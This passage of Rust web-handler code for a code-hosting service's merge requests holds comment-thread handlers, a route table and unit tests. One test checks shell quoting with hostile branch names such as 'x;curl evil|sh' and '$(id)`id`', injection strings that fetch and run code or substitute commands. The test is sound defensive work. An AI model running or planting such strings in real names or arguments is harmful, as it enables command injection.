    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, id)): Path<(String, String, String, String)>,
    Form(f): Form<ReplyForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let id = comment_id(&id)?;
    match state
        .services
        .reply(
            &s.subject,
            (&ns, &repo, n),
            id,
            &f.body,
            (f.mode == "pending", f.resolve.is_some()),
        )
        .await
    {
        Ok(_) => Ok(
            Redirect::to(&back_to(&ns, &repo, n, &f.back, &format!("#thread-{id}")))
                .into_response(),
        ),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct ResolveForm {
    #[serde(default)]
    resolved: String,
    #[serde(default)]
    back: String,
}

async fn thread_resolve(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, id)): Path<(String, String, String, String)>,
    Form(f): Form<ResolveForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let id = comment_id(&id)?;
    state
        .services
        .set_thread_resolved(&s.subject, (&ns, &repo, n), id, f.resolved == "true")
        .await?;
    Ok(Redirect::to(&back_to(&ns, &repo, n, &f.back, &format!("#thread-{id}"))).into_response())
}

fn comment_id(s: &str) -> Result<uuid::Uuid, AppError> {
    s.parse().map_err(|_| AppError::not_found())
}

async fn comment_edit_page(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, id)): Path<(String, String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let id = comment_id(&id)?;
    let (a, m) = state.services.mr(&s.subject, &ns, &repo, n).await?;
    let c = state
        .services
        .mr_timeline(&s.subject, &a, &m)
        .await?
        .into_iter()
        .find_map(|t| match t {
            MrTimelineItem::Comment(TimelineItem::Comment {
                comment, own: true, ..
            }) if comment.id == id && comment.deleted_at.is_none() => Some(comment),
            _ => None,
        })
        .ok_or_else(AppError::not_found)?;
    Ok(render(&EditPage {
        header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
        levels: edit_levels(&ns, &repo, n),
        heading: "Edit comment".to_owned(),
        action: mr_url(&ns, &repo, n, &format!("/comments/{id}/edit")),
        back: mr_url(&ns, &repo, n, &format!("#comment-{id}")),
        title: None,
        body: c.body,
        errors: Vec::new(),
        ctx,
    }))
}

async fn comment_edit(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, id)): Path<(String, String, String, String)>,
    Form(f): Form<CommentForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let id = comment_id(&id)?;
    // The comment must belong to this merge request.
    let (a, m) = state.services.mr(&s.subject, &ns, &repo, n).await?;
    let c = state.services.comment_subject(id).await?;
    if c != *m.id.as_uuid() {
        return Err(AppError::not_found());
    }
    match state
        .services
        .edit_issue_comment(&s.subject, &ns, &repo, id, &f.body)
        .await
    {
        Ok(()) => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, &format!("#comment-{id}"))).into_response())
        }
        Err(ServiceError::Invalid(errors)) => {
            let mut res = render(&EditPage {
                header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
                levels: edit_levels(&ns, &repo, n),
                heading: "Edit comment".to_owned(),
                action: mr_url(&ns, &repo, n, &format!("/comments/{id}/edit")),
                back: mr_url(&ns, &repo, n, &format!("#comment-{id}")),
                title: None,
                body: f.body,
                errors,
                ctx,
            });
            *res.status_mut() = StatusCode::UNPROCESSABLE_ENTITY;
            Ok(res)
        }
        Err(e) => Err(e.into()),
    }
}

async fn comment_op(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n, id, op)): Path<(String, String, String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let id = comment_id(&id)?;
    let (_, m) = state.services.mr(&s.subject, &ns, &repo, n).await?;
    if state.services.comment_subject(id).await? != *m.id.as_uuid() {
        return Err(AppError::not_found());
    }
    match op.as_str() {
        "delete" => {
            state
                .services
                .delete_issue_comment(&s.subject, &ns, &repo, id)
                .await?;
        }
        "hide" | "unhide" => {
            state
                .services
                .hide_issue_comment(&s.subject, &ns, &repo, id, op == "hide")
                .await?;
        }
        _ => return Err(AppError::not_found()),
    }
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response())
}

pub fn router() -> Router<AppState> {
    use axum::routing::{get, post};
    Router::new()
        .route_as(
            "/{ns}/{repo}/merge-requests",
            Access::Resource,
            get(list).post(create),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/views",
            Access::Resource,
            post(save_view),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/views/{id}/delete",
            Access::Resource,
            post(delete_view),
        )
        .route_as("/{ns}/{repo}/compare", Access::Resource, get(compare))
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}",
            Access::Resource,
            get(view),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/commits",
            Access::Resource,
            get(old_commits),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/stack/{pos}/bind",
            Access::Resource,
            post(bind),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/changes/{id}",
            Access::Resource,
            get(change),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/interdiff",
            Access::Resource,
            get(interdiff),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/changes",
            Access::Resource,
            get(stack),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/files",
            Access::Resource,
            get(files),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/edit",
            Access::Resource,
            get(edit_page).post(edit),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/accountable",
            Access::Resource,
            get(handover_page).post(accountable_step),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/state",
            Access::Resource,
            post(set_state),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/accept",
            Access::Resource,
            post(accept),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/draft",
            Access::Resource,
            post(set_draft),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/publish-source",
            Access::Resource,
            post(publish_source),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/maintainer-edits",
            Access::Resource,
            post(set_maintainer_edits),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/landings/{landing}/review",
            Access::Resource,
            post(super::landings::review),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/landings/{landing}/revert",
            Access::Resource,
            post(super::landings::revert),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/restore",
            Access::Resource,
            post(restore),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/comments",
            Access::Resource,
            post(comment),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/threads",
            Access::Resource,
            post(new_thread),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/viewed",
            Access::Resource,
            post(set_viewed),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/threads/{id}/comments",
            Access::Resource,
            post(thread_reply),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/threads/{id}/resolve",
            Access::Resource,
            post(thread_resolve),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/merge",
            Access::Resource,
            post(merge),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/auto-merge",
            Access::Resource,
            post(set_auto_merge),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/checkout",
            Access::Resource,
            post(note_checkout),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/suggestions/apply",
            Access::Resource,
            post(apply_suggestions),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/auto-merge/cancel",
            Access::Resource,
            post(cancel_auto_merge),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/update-branch",
            Access::Resource,
            post(update_branch),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/reviewers",
            Access::Resource,
            post(set_reviewers),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/comments/{id}/edit",
            Access::Resource,
            get(comment_edit_page).post(comment_edit),
        )
        .route_as(
            "/{ns}/{repo}/merge-requests/{n}/comments/{id}/{op}",
            Access::Resource,
            post(comment_op),
        )
}

#[cfg(test)]
mod tests {
    use super::{Card, UNVIEWED_SHOWN, shell_quote, short, tested_words};

    #[test]
    fn conf_review_30_the_timeline_says_what_was_tested() {
        let words = |data: serde_json::Value| tested_words(&data);
        assert_eq!(words(serde_json::json!({"queue": true})), "");
        let with = serde_json::json!({"tested_with": [7]});
        assert_eq!(words(with), ", tested together with !7");
        let with = serde_json::json!({"tested_with": [1, 2, 3, 4, 5, 6, 7]});
        assert_eq!(
            words(with),
            ", tested together with !1, !2, !3, !4, !5 and 2 more"
        );
        let tested = serde_json::json!({"tested_oid": "a".repeat(40), "others": [7, 9], "more": 3});
        let both = serde_json::json!({"tested_with": [2, 4], "tested": tested});
        let oid = "a".repeat(40);
        let commit = short(&oid);
        assert_eq!(
            words(both),
            format!(
                ", tested together with !2 and !4, tested as {commit} before !7, !9 and 3 more \
                 landed in other projects"
            )
        );
    }

    /// Commands to copy highlight as shell code without an error token,
    /// also for branch names full of shell metacharacters, and their
    /// placeholders stay in comments.
    #[test]
    fn copied_commands_are_clean_shell() {
        for name in [
            "topic",
            "fix/a b",
            "x;curl evil|sh",
            "$(id)`id`",
            "it's\"q\"&&",
        ] {
            let (source, target) = (shell_quote(name), shell_quote("main"));
            let (git, jj) = slath_service::merge::conflict_commands(&source, &target);
            let (git2, jj2) =
                slath_service::merge::jj_conflict_commands(&source, &target, "kxwmqrst", "a1b2c3d");
            for code in [git, jj, git2, jj2] {
                let html = slath_markup::shell(&code);
                assert!(!html.contains("hl-err"), "{name}: {html}");
                for line in code.lines().filter(|l| l.contains('<')) {
                    assert!(
                        line.starts_with('#'),
                        "placeholder outside a comment: {line}"
                    );
                }
            }
        }
    }

    fn card(files: usize, all: bool) -> Card {
        Card {
            headline: String::new(),
            reason: String::new(),
            tone: "waiting",
            action: None,
            rows: Vec::new(),
            since: None,
            mergeable: false,
            up_to_date: true,
            unviewed: (0..files).map(|i| format!("f{i}")).collect(),
            all_unviewed: all,
            unviewed_href: String::new(),
            owner_areas: Vec::new(),
            skipped: Vec::new(),
            waiting: Vec::new(),
            passed_later: Vec::new(),
            tier_ladder: Vec::new(),
        }
    }

    fn event(kind: &str, data: serde_json::Value) -> String {
        super::event_view(slath_db::issues::Event {
            id: uuid::Uuid::nil(),
            actor: Some("rhea".to_owned()),
            kind: kind.to_owned(),
            data,
            created_at: time::OffsetDateTime::UNIX_EPOCH,
        })
        .map(|v| v.text)
        .unwrap_or_default()
    }

    #[test]
    fn partial_landings_say_what_landed_and_when_the_rest_stayed() {
        assert_eq!(
            event(
                "changes_landed",
                serde_json::json!({"changes": ["kxyzabcdefgh", "lmnopqrstuvw"], "target": "main", "strategy": "rebase"})
            ),
            "landed changes kxyzabcd, lmnopqrs into main (rebase); the rest is still open"
        );
        assert_eq!(
            event(
                "changes_landed",
                serde_json::json!({"changes": ["kxyzabcdefgh"], "target": "main"})
            ),
            "pushed change kxyzabcd to main; the rest is still open"
        );
        assert_eq!(
            event("rest_not_rebased", serde_json::json!({"target": "main"})),
            "couldn't rebase the rest of the stack onto main: the branch moved meanwhile. Update the branch with a rebase to drop what landed"
        );
    }

    #[test]
    fn the_card_names_five_unviewed_files_then_how_many_more() {
        let c = card(UNVIEWED_SHOWN + 7, false);
        assert_eq!(c.unviewed_shown().len(), UNVIEWED_SHOWN);
        assert_eq!(c.unviewed_more(), 7);
        let c = card(3, false);
        assert_eq!((c.unviewed_shown().len(), c.unviewed_more()), (3, 0));
        // One more than five is shown, not hidden behind "and 1 more".
        let c = card(UNVIEWED_SHOWN + 1, false);
        assert_eq!(
            (c.unviewed_shown().len(), c.unviewed_more()),
            (UNVIEWED_SHOWN + 1, 0)
        );
        let c = card(UNVIEWED_SHOWN + 2, false);
        assert_eq!(
            (c.unviewed_shown().len(), c.unviewed_more()),
            (UNVIEWED_SHOWN, 2)
        );
        let c = card(UNVIEWED_SHOWN + 7, true);
        assert_eq!(
            (c.unviewed_shown().len(), c.unviewed_more()),
            (UNVIEWED_SHOWN + 7, 0)
        );
    }
}
